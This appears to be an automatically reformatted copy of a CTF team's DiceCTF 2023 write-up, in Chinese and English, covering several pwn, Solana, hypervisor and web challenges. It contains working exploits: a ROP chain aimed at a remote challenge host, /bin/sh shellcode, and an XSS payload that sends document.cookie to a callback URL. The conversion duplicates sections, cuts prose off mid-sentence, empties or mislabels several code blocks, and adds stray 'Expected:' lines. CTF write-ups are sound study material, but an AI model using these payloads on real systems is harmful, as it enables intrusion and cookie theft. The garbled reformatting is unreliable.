# DiceCTF 2023 Writeup - CN

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-923DBBEB4C664A60`
> Repository: r3kapig/writeup
> Original path: 20230206-DiceCTF2023-CN/README.md
> Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20230206-DiceCTF2023-CN/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** 20230206 DiceCTF 2023 CN
**Difficulty:** 

## Description

This competition has won the second place🥈. Now the writeup of the members is sorted out as follows, and we can exchange and learn with you. Interested masters are welcome to submit their resumes to root@r3kapig.com, and we will contact you in time.

## Concept

This competition has won the second place🥈. Now the writeup of the members is sorted out as follows, and we can exchange and learn with you. Interested masters are welcome to submit their resumes to root@r3kapig.com, and we will contact you in time.

## Objective

Reproduce the documented solution for DiceCTF 2023 Writeup - CN and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Bop:
- OtterWorld:
- OtterWorld: (command 2)
- OtterWorld: (command 3)

## Tools

curl, python, pwntools, file, gmpy2, pycryptodome, z3, sage, strings, strace, docker

## Phases

### analysis: Bop:

一道简单的栈迁移pwn题，但是设置了沙箱只允许orw。然而用libc中的open函数会调用openat，需要通过syscall来直接调用open，有“syscall;ret”的gadget但是被笔者忽略了，所以笔者只用了syscall gadget来执行open，然后用libc中的read和write输出flag。为了在ROP中正常使用syscall，必须覆写libc中的canary

```python
from pwn import *

#p = process('bop')
p = remote('mc.ax', 30284)

pay = b'a'*32 + p64(0x404120-0x8)
pay += p64(0x00000000004013d3+1) #ret
pay += p64(0x00000000004013d3) #pop_rdi
pay += p64(0x404090)
pay += p64(0x4010F0) #printf
pay += p64(0x00000000004013d3) #pop_rdi
pay += p64(0x404100) #bss
pay += p64(0x401100) #gets
pay += p64(0x401364) #leave_ret

p.sendline(pay)

libc_base = u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00')) - 0x1ec980
print(f'libc_base = {hex(libc_base)}')

pay = b'flag.txt'.ljust(32,b'\x00')

pay += p64(0x00000000004013d3) #pop_rdi
pay += p64(0x0)
pay += p64(libc_base+0x000000000002601f) #pop_rsi
pay += p64(libc_base - 0x2898)
pay += p64(libc_base+0x0000000000142c92) #pop_rdx
pay += p64(0x8)
pay += p64(libc_base+0x10dfc0) #read

pay += p64(0x00000000004013d3) #pop_rdi
pay += p64(0x404100)
pay += p64(libc_base+0x000000000002601f) #pop_rsi
pay += p64(0x0)
pay += p64(libc_base+0x0000000000036174) #pop_rax
pay += p64(0x2) #open
pay += p64(libc_base+0x000000000007f1d2)
pay += p64(libc_base+0x25EE2) #syscall

pay += p64(0x0061616161616161) * 13

pay += p64(0x00000000004013d3) #pop_rdi
pay += p64(0x3)
pay += p64(libc_base+0x000000000002601f) #pop_rsi
pay += p64(0x404300)
pay += p64(libc_base+0x0000000000142c92) #pop_rdx
pay += p64(0x100)
pay += p64(libc_base+0x10dfc0) #read

pay += p64(0x00000000004013d3) #pop_rdi
pay += p64(0x1)
pay += p64(libc_base+0x000000000002601f) #pop_rsi
pay += p64(0x404300)
pay += p64(libc_base+0x0000000000142c92) #pop_rdx
pay += p64(0x100)
pay += p64(libc_base+0x10e060) #write

p.sendline(pay)

p.sendline(p64(0x0061616161616161))

p.interactive()
```

### analysis: OtterWorld:

这道题比较直接，只有一个地方比较有用.在 framework/chall/programs/chall/src/lib.rs 里： 要解这道题，我们给server的password的public key必须要以osec开头。每个Solana的公钥都是base58编码的，我们可以从服务器里的记录里查看一些公钥的例子。我们可以随机选一个公钥并把他转换成十进制，然后把前四个数字转换成osec的十进制，也就是111 115 101 99。最后我们再把修改过的十进制编译回base58。（修改过的公钥例如：8W4K4D8y1y7nXqNAYc3CtBMWj1dFDJRxrSbqffLTSg8u）这将是我们发送给服务器的password exp: framework-solve/solve/programs/solve/src/lib.rs: framework-solve/src/main.rs:

```rust
#[account(
    constraint = password.key().as_ref()[..4] == b"osec"[..]
)]
pub password: <REDACTED_SECRET>,
```

### analysis: OtterWorld: (command 2)

这道题比较直接，只有一个地方比较有用.在 framework/chall/programs/chall/src/lib.rs 里： 要解这道题，我们给server的password的public key必须要以osec开头。每个Solana的公钥都是base58编码的，我们可以从服务器里的记录里查看一些公钥的例子。我们可以随机选一个公钥并把他转换成十进制，然后把前四个数字转换成osec的十进制，也就是111 115 101 99。最后我们再把修改过的十进制编译回base58。（修改过的公钥例如：8W4K4D8y1y7nXqNAYc3CtBMWj1dFDJRxrSbqffLTSg8u）这将是我们发送给服务器的password exp: framework-solve/solve/programs/solve/src/lib.rs: framework-solve/src/main.rs:

```rust
use anchor_lang::prelude::*;
use anchor_spl::token:<REDACTED_SECRET>;
declare_id!("osecio1111111111111111111111111111111111111");
#[program]
pub mod solve {
    use super::*;

    pub fn get_flag(ctx: Context) -> Result {
        let get_flag_acc = chall::cpi::accounts::GetFlag {
            flag:ctx.accounts.state.to_account_info(),
            password: <REDACTED_SECRET>,
            payer: ctx.accounts.payer.to_account_info(),
            system_program: ctx.accounts.system_program.to_account_info(),
            rent: ctx.accounts.rent.to_account_info(),
        };
        let cpi_deposit = CpiContext::new(ctx.accounts.chall.to_account_info(), get_flag_acc);
        chall::cpi::get_flag(cpi_deposit)?;
        Ok(())
    }
}
#[derive(Accounts)]
pub struct GetFlag {
    #[account(mut)]
    pub state: AccountInfo,
    pub password: <REDACTED_SECRET>,
    #[account(mut)]
    pub payer: Signer,
    pub system_program: Program,
    pub token_program: Program,
    pub rent: Sysvar,
    pub chall: Program
}
```

### analysis: OtterWorld: (command 3)

这道题比较直接，只有一个地方比较有用.在 framework/chall/programs/chall/src/lib.rs 里： 要解这道题，我们给server的password的public key必须要以osec开头。每个Solana的公钥都是base58编码的，我们可以从服务器里的记录里查看一些公钥的例子。我们可以随机选一个公钥并把他转换成十进制，然后把前四个数字转换成osec的十进制，也就是111 115 101 99。最后我们再把修改过的十进制编译回base58。（修改过的公钥例如：8W4K4D8y1y7nXqNAYc3CtBMWj1dFDJRxrSbqffLTSg8u）这将是我们发送给服务器的password exp: framework-solve/solve/programs/solve/src/lib.rs: framework-solve/src/main.rs:

```rust
use chall::anchor_lang::{InstructionData, ToAccountMetas};
use chall::FLAG_SEED;
use solana_program::pubkey;
use solana_program::pubkey::Pubkey;
use std::net::TcpStream;
use std::{error::Error, fs, io::prelude::*, io::BufReader, str::FromStr};

fn get_line(reader: &mut BufReader) -> Result> {
    let mut line = String::new();
    reader.read_line(&mut line)?;

    let ret = line
        .split(':')
        .nth(1)
        .ok_or("invalid input")?
        .trim()
        .to_string();

    Ok(ret)
}

fn main() -> Result> {
    let mut stream = TcpStream::connect("127.0.0.1:8080")?;
    let mut reader = BufReader::new(stream.try_clone().unwrap());
    let mut line = String::new();
    let so_data = fs::read("./solve/target/deploy/solve.so")?;
    reader.read_line(&mut line)?;
    writeln!(stream, "{}", solve::ID)?;
    reader.read_line(&mut line)?;
    writeln!(stream, "{}", so_data.len())?;
    stream.write_all(&so_data)?;
    let chall_id = chall::ID;
    let user = Pubkey::from_str(&get_line(&mut reader)?)?;
    let ix = solve::instruction::GetFlag {};
    let data = ix.data();
    let password = <REDACTED_SECRET>"8W4K4D8y1y7nXqNAYc3CtBMWj1dFDJRxrSbqffLTSg8u")?;
    let state = Pubkey::find_program_address(&[FLAG_SEED], &chall_id).0;
    let ix_accounts = solve::accounts::GetFlag {
        state,
        password: <REDACTED_SECRET>,
        payer: user,
        token_program: spl_token::ID,
        chall: chall_id,
        system_program: solana_program::system_program::ID,
        rent: solana_program::sysvar::rent::ID,
    };
    let metas = ix_accounts.to_account_metas(None);
    reader.read_line(&mut line)?;
    writeln!(stream, "{}", metas.len())?;
    for meta in metas {
        let mut meta_str = String::new();
        meta_str.push('m');
        if meta.is_writable {
            meta_str.push('w');
        }
        if meta.is_signer {
            meta_str.push('s');
        }
        meta_str.push(' ');
        meta_str.push_str(&meta.pubkey.to_string());

        writeln!(stream, "{}", meta_str)?;
        stream.flush()?;
    }
    reader.read_line(&mut line)?;
    writeln!(stream, "{}", data.len())?;
    stream.write_all(&data)?;
    stream.flush()?;
    line.clear();
    while reader.read_line(&mut line)? != 0 {
        print!("{}", line);
        line.clear();
    }
    Ok(())
}
```

### analysis: Baby Solana:

分析服务器代码后，可以看出我们必须要把state.x和state.y都变成0。 它们一开始分别是1000000和1000001。然而，唯一能修改这两个变量的函数是swap（虽然它的名字叫swap，但他并不是在互换） swap 的运作方式如下： 可以看出，它们并没有检查amt是否为负数。我们先要把state.fee改成-100，然后把 amt设置为-1000000，这样一来，state.x和 state.y都会变成0。 framework-solve/solve/programs/solve/src/lib.rs:

```rust
state.x += amt;
state.y += amt;

state.x += state.fee * state.x / 100;
state.y += state.fee * state.y / 100;
```

### analysis: Baby Solana: (command 2)

分析服务器代码后，可以看出我们必须要把state.x和state.y都变成0。 它们一开始分别是1000000和1000001。然而，唯一能修改这两个变量的函数是swap（虽然它的名字叫swap，但他并不是在互换） swap 的运作方式如下： 可以看出，它们并没有检查amt是否为负数。我们先要把state.fee改成-100，然后把 amt设置为-1000000，这样一来，state.x和 state.y都会变成0。 framework-solve/solve/programs/solve/src/lib.rs:

```rust
use anchor_lang::prelude::*;

use anchor_spl::token:<REDACTED_SECRET>;
declare_id!("osecio1111111111111111111111111111111111111");

#[program]
pub mod solve {
    use super::*;

    pub fn get_flag(ctx: Context) -> Result {

        let auth_fee_accounts = chall::cpi::accounts::AuthFee{
            state: ctx.accounts.state.to_account_info(),
            payer: ctx.accounts.payer.to_account_info(),
            system_program: ctx.accounts.system_program.to_account_info(),
            rent: ctx.accounts.rent.to_account_info(),
        };
        let cpi_set_fee = CpiContext::new(ctx.accounts.chall.to_account_info(), auth_fee_accounts);
        chall::cpi::set_fee(cpi_set_fee, -100)?;

        // swap
        let swap_accounts = chall::cpi::accounts::Swap{
            state: ctx.accounts.state.to_account_info(),
            payer: ctx.accounts.payer.to_account_info(),
            system_program: ctx.accounts.system_program.to_account_info(),
            rent: ctx.accounts.rent.to_account_info(),
        };
        let cpi_swap = CpiContext::new(ctx.accounts.chall.to_account_info(), swap_accounts);
        chall::cpi::swap(cpi_swap, -1000000)?;

        Ok(())
    }
}
#[derive(Accounts)]
pub struct GetFlag {
    #[account(mut)]
    pub state: AccountInfo,
    #[account(mut)]
    pub payer: Signer,

    pub system_program: Program,
    pub token_program: Program,
    pub rent: Sysvar,
    pub chall: Program
}
```

### analysis: dicer-visor:

Dicer-visor 是使用kvm API去执行一个Linux内核，并映射了文件系统。在设置了内存和寄存器后会进入run_vm函数，申请一段 rwx 的内存区域jit_mem。在while循环中读取从内核IO端口得到的数据。 vuln.ko是内核中的一个可利用模块，write可以向shellcode的数组中写入大小为0x100的数据。ioctl有两个命令: 0xBEEF：向0xD1CE输出0xD1CE 0xDEAD：逐个字地向0xDEAD输出shellcode中的内容 在run_vm中，当接收到0xDICE，会去执行jit_mem中的指令。当接收到0xDEAD，将得到的数据放到jit_mem中。所以，我们只要把shellcode写到jit_mem 然后执行就可以。程序没有禁止execve，可以直接执行execve("/bin/sh")。

```c
#include "./exploit.h"

int global_fd;

void cmd1() { ioctl(global_fd, 0xBEEF, NULL); }

void cmd2() { ioctl(global_fd, 0xDEAD, NULL); }

int main() {
  global_fd = open("/dev/exploited-device", O_RDWR);
  if (global_fd < 0) {
    die("[!] Failed to open /dev/exploited-device");
  }
  unsigned char sc[] = "H\xb8/bin/sh\x00PH\x89\xe7H1\xd2H1\xf6j;X\x0f\x05";

  char buf[0x100];
  memset(buf, 0x90, sizeof(buf));
  memcpy(buf, sc, sizeof(sc));
  write(global_fd, buf, sizeof(buf));

  cmd2();
  cmd1();

  return 0;
}
```

### analysis: Recursive-csp:

可以通过?source拿到源码: 可以发现，CSP Header半可控。 如果需要做到XSS，那么需要使得我们注入的script tag的nonce和整个payload crc32之后的值相同。 考虑到crc32算法碰撞率较高，直接暴力碰撞即可。PoC如下：

```python
recursive-csp
  
  
    Hello, !
    Enter your name:
```

### analysis: Recursive-csp: (command 2)

可以通过?source拿到源码: 可以发现，CSP Header半可控。 如果需要做到XSS，那么需要使得我们注入的script tag的nonce和整个payload crc32之后的值相同。 考虑到crc32算法碰撞率较高，直接暴力碰撞即可。PoC如下：

```javascript
import crc from "crc/crc32";

const target = "e8b7be43";
const script = `location.href='https://mycallback/'+document.cookie`;

const printables =
  "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ!\"#$%&'()*+,-./:;?@[\\]^_`{|}~ \t\n\r\x0b\x0c";

for (const a of printables) {
  for (const b of printables) {
    for (const c of printables) {
      for (const d of printables) {
        for (const e of printables) {
          const result = script + a + b + c + d + e;
          const digest = crc(result).toString(16);
          if (digest === target) {
            console.log(result);
            process.exit(0);
          }
        }
      }
    }
  }
}
```

### analysis: scorescope:

题目给了一个template.py 结合题目可以判断是一个oj系统，会对我们上传的代码进行测试。这些函数的实现并不难，但是由于最后有一个hidden用例似乎是无论如何都会error 这就导致了测试在正常情况下无法全部通过，于是尝试一些pyjail技巧: 可以发现题目做出了一些限制，经过一些尝试后也没有发现绕过的方法，于是尝试访问main看看能不能拿到一些有用的信息: tests数组的内容跟 web 显示的测试用例相同，如果能够覆盖的活就可以实现控制测试用例了:

```python
# DICE 1001
# Homework 3
#
# @author [full name]
# @student_id [student id]
#
# Collaborators:
# - [list collaborators here]
#
# Resources:
# - [list resources consulted]

def add(a, b):
    '''
    Return the sum of a and b.

    Parameters:
        a (int): The first number to add.
        b (int): The second number to add.

    Returns:
        int: The sum of a and b.
    '''

    ######## YOUR CODE ########

    raise NotImplementedError

    ###########################

def longest(words):
    ...

def common(a, b):
    ...

def favorite():
    ...

def factor(n):
    ...

def preimage(hash):
    ...

def magic():
    ...
```

### analysis: scorescope: (command 2)

题目给了一个template.py 结合题目可以判断是一个oj系统，会对我们上传的代码进行测试。这些函数的实现并不难，但是由于最后有一个hidden用例似乎是无论如何都会error 这就导致了测试在正常情况下无法全部通过，于是尝试一些pyjail技巧: 可以发现题目做出了一些限制，经过一些尝试后也没有发现绕过的方法，于是尝试访问main看看能不能拿到一些有用的信息: tests数组的内容跟 web 显示的测试用例相同，如果能够覆盖的活就可以实现控制测试用例了:

```python
{
    '__name__': '__main__', 
    '__doc__': None, 
    '__package__': None, 
    '__loader__': , 
    '__spec__': None, 
    '__annotations__': {}, 
    '__builtins__': , 
    '__file__': '/app/run', 
    '__cached__': None, 
    'json': , 
    'sys': , 
    'TestCase': , 
    'TestLoader': , 
    'TextTestRunner': , 
    'SilentResult': , 
    'SubmissionImporter': , 
    'suite': ]>, 
        ]>, 
        , 
        , 
        , 
        , 
        ]>]>, 
        , 
        , 
        , 
        , 
        , 
        ]>]>, 
        , 
        ]>]>, 
        , 
        , 
        , 
        ]>]>, 
        , 
        , 
        ]>]>, 
        , 
        , 
        , 
        ]>]>, 
        ]>]>]>, 
    'tests': [
        'test_hidden', 
        'test_magic_a', 
        'test_magic_b', 
        'test_magic_c', 
        'test_preimage_a', 
        'test_preimage_b', 
        'test_factor_bigger', 
        'test_factor_large', 
        'test_factor_small', 
        'test_favorite', 
        'test_common_consecutive', 
        'test_common_empty', 
        'test_common_many', 
        'test_common_nonconsecutive', 
        'test_common_single', 
        'test_longest_empty', 
        'test_longest_multiple', 
        'test_longest_multiple_tie', 
        'test_longest_single', 
        'test_add_mixed', 
        'test_add_negative', 
        'test_add_positive'
    ], 
    'stack': [], 
    'current': 
    ]>, 
    'test': , 
    'submission': 'import __main__\r\n\r\ndef add(a, b):\r\n    raise BaseException(vars(__main__))', 
    'f': , 
    'stdout': ' mode='w' encoding='utf-8'>, 
    'stderr': ' mode='w' encoding='utf-8'>
}
```

### analysis: Codebox:

这题后端从 req.query.code 提取 img 标签，并且将它们的 src 添加到 CSP header 里，这里可以注入分号，也就是追加任意的 CSP 前端设置flag的代码如下: flag是通过innerHTML直接写入到DOM里，如果在CSP header里指定 require-trusted-types-for 'script' ，这个 innerHTML 的赋值就会因为字符串没有经过 Trusted-Types 处理而违反CSP规则。 违反CSP规则可以通过 report-uri 或者 report-to 来上报给指定的地址，上报的内容会包含一小部分错误详情。 构造如下 payload 并访问： 可以发现确实违反了 require-trusted-types-for 并且触发了 report-uri 将错误发送给了 example.com，但错误发生在 if (code) 里面的设置 iframe srcdoc 这里，这导致后面设置flag的代码并没有被执行到。怎样能不在 iframe srcdoc这里违反 CSP 呢，答案是不进入 if(code) 里面这段代码，看

```javascript
const csp = [
        "default-src 'none'",
        "style-src 'unsafe-inline'",
        "script-src 'unsafe-inline'",
    ];

    if (images.length) {
        csp.push(`img-src ${images.join(' ')}`);
    }

    res.header('Content-Security-Policy', csp.join('; '));
```

### analysis: Bop:

It's a simple, stack pivot chall, but since seccomp is set, only open, read, and write are available. However, libc's open actually uses openat syscall, so I can't use it. You can run open via the syscall gadget. There was a "syscall; ret;" gadget, but I overlooked it, so I just used the syscall gadget. In order to use the syscall gadget for ROP, the master canary of libc must be overwritten.

```python
from pwn import *

#p = process('bop')
p = remote('mc.ax', 30284)

pay = b'a'*32 + p64(0x404120-0x8)
pay += p64(0x00000000004013d3+1) #ret
pay += p64(0x00000000004013d3) #pop_rdi
pay += p64(0x404090)
pay += p64(0x4010F0) #printf
pay += p64(0x00000000004013d3) #pop_rdi
pay += p64(0x404100) #bss
pay += p64(0x401100) #gets
pay += p64(0x401364) #leave_ret

p.sendline(pay)

libc_base = u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00')) - 0x1ec980
print(f'libc_base = {hex(libc_base)}')

pay = b'flag.txt'.ljust(32,b'\x00')

pay += p64(0x00000000004013d3) #pop_rdi
pay += p64(0x0)
pay += p64(libc_base+0x000000000002601f) #pop_rsi
pay += p64(libc_base - 0x2898)
pay += p64(libc_base+0x0000000000142c92) #pop_rdx
pay += p64(0x8)
pay += p64(libc_base+0x10dfc0) #read

pay += p64(0x00000000004013d3) #pop_rdi
pay += p64(0x404100)
pay += p64(libc_base+0x000000000002601f) #pop_rsi
pay += p64(0x0)
pay += p64(libc_base+0x0000000000036174) #pop_rax
pay += p64(0x2) #open
pay += p64(libc_base+0x000000000007f1d2)
pay += p64(libc_base+0x25EE2) #syscall

pay += p64(0x0061616161616161) * 13

pay += p64(0x00000000004013d3) #pop_rdi
pay += p64(0x3)
pay += p64(libc_base+0x000000000002601f) #pop_rsi
pay += p64(0x404300)
pay += p64(libc_base+0x0000000000142c92) #pop_rdx
pay += p64(0x100)
pay += p64(libc_base+0x10dfc0) #read

pay += p64(0x00000000004013d3) #pop_rdi
pay += p64(0x1)
pay += p64(libc_base+0x000000000002601f) #pop_rsi
pay += p64(0x404300)
pay += p64(libc_base+0x0000000000142c92) #pop_rdx
pay += p64(0x100)
pay += p64(libc_base+0x10e060) #write

p.sendline(pay)

p.sendline(p64(0x0061616161616161))

p.interactive()
```

### analysis: OtterWorld:

The code for this challenge is fairly simple and straightforward. The only thing that stands out is the following constraints in framework/chall/programs/chall/src/lib.rs To solve this challenge, we need to pass in a password that has a decoded public key with the first 4 bytes as "osec" Solana public keys are base58 encoded, you can get an idea of what it looks like in the server log. To generate a public key which the first 4 bytes are "osec", we can take an existing key and convert it into de

```rust
#[account(
    constraint = password.key().as_ref()[..4] == b"osec"[..]
)]
pub password: <REDACTED_SECRET>,
```

### analysis: OtterWorld: (command 2)

The code for this challenge is fairly simple and straightforward. The only thing that stands out is the following constraints in framework/chall/programs/chall/src/lib.rs To solve this challenge, we need to pass in a password that has a decoded public key with the first 4 bytes as "osec" Solana public keys are base58 encoded, you can get an idea of what it looks like in the server log. To generate a public key which the first 4 bytes are "osec", we can take an existing key and convert it into de

```rust
use anchor_lang::prelude::*;

use anchor_spl::token:<REDACTED_SECRET>;

declare_id!("osecio1111111111111111111111111111111111111");

#[program]
pub mod solve {
    use super::*;

    pub fn get_flag(ctx: Context) -> Result {
        
        
        let get_flag_acc = chall::cpi::accounts::GetFlag {
            flag:ctx.accounts.state.to_account_info(),
            password: <REDACTED_SECRET>,
            payer: ctx.accounts.payer.to_account_info(),
            system_program: ctx.accounts.system_program.to_account_info(),
            rent: ctx.accounts.rent.to_account_info(),
        };

        let cpi_deposit = CpiContext::new(ctx.accounts.chall.to_account_info(), get_flag_acc);
        chall::cpi::get_flag(cpi_deposit)?;
        Ok(())
    }
}

#[derive(Accounts)]
pub struct GetFlag {
    #[account(mut)]
    pub state: AccountInfo,
    pub password: <REDACTED_SECRET>,
    #[account(mut)]
    pub payer: Signer,
    pub system_program: Program,
    pub token_program: Program,
    pub rent: Sysvar,
    pub chall: Program
}
```

### analysis: OtterWorld: (command 3)

The code for this challenge is fairly simple and straightforward. The only thing that stands out is the following constraints in framework/chall/programs/chall/src/lib.rs To solve this challenge, we need to pass in a password that has a decoded public key with the first 4 bytes as "osec" Solana public keys are base58 encoded, you can get an idea of what it looks like in the server log. To generate a public key which the first 4 bytes are "osec", we can take an existing key and convert it into de

```rust
use chall::anchor_lang::{InstructionData, ToAccountMetas};
use chall::FLAG_SEED;
use solana_program::pubkey;
use solana_program::pubkey::Pubkey;
use std::net::TcpStream;
use std::{error::Error, fs, io::prelude::*, io::BufReader, str::FromStr};

fn get_line(reader: &mut BufReader) -> Result> {
    let mut line = String::new();
    reader.read_line(&mut line)?;

    let ret = line
        .split(':')
        .nth(1)
        .ok_or("invalid input")?
        .trim()
        .to_string();

    Ok(ret)
}

fn main() -> Result> {
    let mut stream = TcpStream::connect("127.0.0.1:8080")?;
    let mut reader = BufReader::new(stream.try_clone().unwrap());

    let mut line = String::new();

    let so_data = fs::read("./solve/target/deploy/solve.so")?;

    reader.read_line(&mut line)?;
    writeln!(stream, "{}", solve::ID)?;
    reader.read_line(&mut line)?;
    writeln!(stream, "{}", so_data.len())?;
    stream.write_all(&so_data)?;

    let chall_id = chall::ID;

    let user = Pubkey::from_str(&get_line(&mut reader)?)?;

    let ix = solve::instruction::GetFlag {};
    let data = ix.data();

    let password = <REDACTED_SECRET>"8W4K4D8y1y7nXqNAYc3CtBMWj1dFDJRxrSbqffLTSg8u")?;
    let state = Pubkey::find_program_address(&[FLAG_SEED], &chall_id).0;
    let ix_accounts = solve::accounts::GetFlag {
        state,
        password: <REDACTED_SECRET>,
        payer: user,
        token_program: spl_token::ID,
        chall: chall_id,
        system_program: solana_program::system_program::ID,
        rent: solana_program::sysvar::rent::ID,
    };

    let metas = ix_accounts.to_account_metas(None);

    reader.read_line(&mut line)?;
    writeln!(stream, "{}", metas.len())?;
    for meta in metas {
        let mut meta_str = String::new();
        meta_str.push('m');
        if meta.is_writable {
            meta_str.push('w');
        }
        if meta.is_signer {
            meta_str.push('s');
        }
        meta_str.push(' ');
        meta_str.push_str(&meta.pubkey.to_string());

        writeln!(stream, "{}", meta_str)?;
        stream.flush()?;
    }

    reader.read_line(&mut line)?;
    writeln!(stream, "{}", data.len())?;
    stream.write_all(&data)?;

    stream.flush()?;

    line.clear();
    while reader.read_line(&mut line)? != 0 {
        print!("{}", line);
        line.clear();
    }

    Ok(())
}
```

### analysis: Baby Solana:

After analyzing the server code, you can see that we need to make state.x and state.y to be both 0 after the server finishes running our transaction. Those values are initialized to 1000000 and 1000001 at program start. The only function we are given that can directly modify those values is the swap function. The swap function does not actually swap any values, it simply increases state.x and state.y according to the amt argument that is passed-in by the user, and then increases by state.fee * s

```rust
use anchor_lang::prelude::*;

use anchor_spl::token:<REDACTED_SECRET>;
declare_id!("osecio1111111111111111111111111111111111111");

#[program]
pub mod solve {
    use super::*;

    pub fn get_flag(ctx: Context) -> Result {

        let auth_fee_accounts = chall::cpi::accounts::AuthFee{
            state: ctx.accounts.state.to_account_info(),
            payer: ctx.accounts.payer.to_account_info(),
            system_program: ctx.accounts.system_program.to_account_info(),
            rent: ctx.accounts.rent.to_account_info(),
        };
        let cpi_set_fee = CpiContext::new(ctx.accounts.chall.to_account_info(), auth_fee_accounts);
        chall::cpi::set_fee(cpi_set_fee, -100)?;

        // swap
        let swap_accounts = chall::cpi::accounts::Swap{
            state: ctx.accounts.state.to_account_info(),
            payer: ctx.accounts.payer.to_account_info(),
            system_program: ctx.accounts.system_program.to_account_info(),
            rent: ctx.accounts.rent.to_account_info(),
        };
        let cpi_swap = CpiContext::new(ctx.accounts.chall.to_account_info(), swap_accounts);
        chall::cpi::swap(cpi_swap, -1000000)?;

        Ok(())
    }
}
#[derive(Accounts)]
pub struct GetFlag {
    #[account(mut)]
    pub state: AccountInfo,
    #[account(mut)]
    pub payer: Signer,

    pub system_program: Program,
    pub token_program: Program,
    pub rent: Sysvar,
    pub chall: Program
}
```

### analysis: dicer-visor:

This program uses kvm API to execute a kernel with rootfs. In the kernel, the vuln.ko could be used to out some data to visor.The function run_vm in the dicer-visor allocates a rwx memory called jit_mem. In vuln.ko, there are two ioctl cmd: 0xBEEF: outword 0xDICE 0xDEAD: outword from shellcode array. And we can use write to write shellcode to the array. In dicer-visor, 0xDEAD cmd will copy shellcode to jit_mem and 0xBEEF cmd will jump to jit_mem and execute our shellcode. So, we just need to wri

```c
#include "./exploit.h"

int global_fd;

void cmd1() { ioctl(global_fd, 0xBEEF, NULL); }

void cmd2() { ioctl(global_fd, 0xDEAD, NULL); }

int main() {
  global_fd = open("/dev/exploited-device", O_RDWR);
  if (global_fd < 0) {
    die("[!] Failed to open /dev/exploited-device");
  }
  unsigned char sc[] = "H\xb8/bin/sh\x00PH\x89\xe7H1\xd2H1\xf6j;X\x0f\x05";

  char buf[0x100];
  memset(buf, 0x90, sizeof(buf));
  memcpy(buf, sc, sizeof(sc));
  write(global_fd, buf, sizeof(buf));

  cmd2();
  cmd1();

  return 0;
}
```

### analysis: Recursive-csp:

You can get the source code through ?source: It can be found that the CSP Header is semi-controllable. If you need to do XSS, you need to make the nonce of the script tag we injected be the same as the value after crc32 of the entire payload. Considering the high collision rate of the crc32 algorithm, direct violent collision is sufficient. The PoCs are as follows:

```php
recursive-csp
  
  
    Hello, !
    Enter your name:
```

### analysis: Recursive-csp: (command 2)

You can get the source code through ?source: It can be found that the CSP Header is semi-controllable. If you need to do XSS, you need to make the nonce of the script tag we injected be the same as the value after crc32 of the entire payload. Considering the high collision rate of the crc32 algorithm, direct violent collision is sufficient. The PoCs are as follows:

```javascript
import crc from "crc/crc32";

const target = "e8b7be43";
const script = `location.href='https://mycallback/'+document.cookie`;

const printables =
  "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ!\"#$%&'()*+,-./:;?@[\\]^_`{|}~ \t\n\r\x0b\x0c";

for (const a of printables) {
  for (const b of printables) {
    for (const c of printables) {
      for (const d of printables) {
        for (const e of printables) {
          const result = script + a + b + c + d + e;
          const digest = crc(result).toString(16);
          if (digest === target) {
            console.log(result);
            process.exit(0);
          }
        }
      }
    }
  }
}
```

### analysis: Scorescope:

this challenge show you a file named template.py: Combined with the challenge, it can be judged that it is an oj system, and the code we upload will be tested. The implementation of these functions is not difficult, but since there is a hidden use case at the end it seems to be an error anyway This leads to the failure of all tests to pass under normal circumstances, so try some pyjail techniques: It can be found that the challenge has made some restrictions, and after some attempts, there is no

```python
# DICE 1001
# Homework 3
#
# @author [full name]
# @student_id [student id]
#
# Collaborators:
# - [list collaborators here]
#
# Resources:
# - [list resources consulted]

def add(a, b):
    '''
    Return the sum of a and b.

    Parameters:
        a (int): The first number to add.
        b (int): The second number to add.

    Returns:
        int: The sum of a and b.
    '''

    ######## YOUR CODE ########

    raise NotImplementedError

    ###########################

def longest(words):
    ...

def common(a, b):
    ...

def favorite():
    ...

def factor(n):
    ...

def preimage(hash):
    ...

def magic():
    ...
```

**Expected:** show you a file named template.

### analysis: Scorescope: (command 2)

this challenge show you a file named template.py: Combined with the challenge, it can be judged that it is an oj system, and the code we upload will be tested. The implementation of these functions is not difficult, but since there is a hidden use case at the end it seems to be an error anyway This leads to the failure of all tests to pass under normal circumstances, so try some pyjail techniques: It can be found that the challenge has made some restrictions, and after some attempts, there is no

Documented artifact:
{
    '__name__': '__main__', 
    '__doc__': None, 
    '__package__': None, 
    '__loader__': , 
    '__spec__': None, 
    '__annotations__': {}, 
    '__builtins__': , 
    '__file__': '/app/run', 
    '__cached__': None, 
    'json': , 
    'sys': , 
    'TestCase': , 
    'TestLoader': , 
    'TextTestRunner': , 
    'SilentResult': , 
    'SubmissionImporter': , 
    'suite': ]>, 
        ]>, 
        , 
        , 
        <test_2_longest.TestLongest testMet

**Expected:** show you a file named template.

### analysis: Codebox:

The backend code extracts the img tags from req.query.code, and adds their src attributs to the CSP header. Here we can inject a semicolon. In other words, we can append any CSP directive. The code for setting the flag on the front end is as follows: The code for setting the flag on the front end is as follows: The flag is directly written into the DOM through innerHTML. If require-trusted-types-for 'script' is specified in the CSP header, the assignment of the innerHTML will violate the CSP dir

```javascript
const csp = [
        "default-src 'none'",
        "style-src 'unsafe-inline'",
        "script-src 'unsafe-inline'",
    ];

    if (images.length) {
        csp.push(`img-src ${images.join(' ')}`);
    }

    res.header('Content-Security-Policy', csp.join('; '));
```

**Expected:** returns the first one when there are multiple identical parameters.

### analysis: Codebox: (command 2)

The backend code extracts the img tags from req.query.code, and adds their src attributs to the CSP header. Here we can inject a semicolon. In other words, we can append any CSP directive. The code for setting the flag on the front end is as follows: The code for setting the flag on the front end is as follows: The flag is directly written into the DOM through innerHTML. If require-trusted-types-for 'script' is specified in the CSP header, the assignment of the innerHTML will violate the CSP dir

Documented artifact:

    const code = new URL(window.location.href).searchParams.get('code');
    if (code) {
        const frame = document.createElement('iframe');
        frame.srcdoc = code;
        frame.sandbox = '';
        frame.width = '100%';
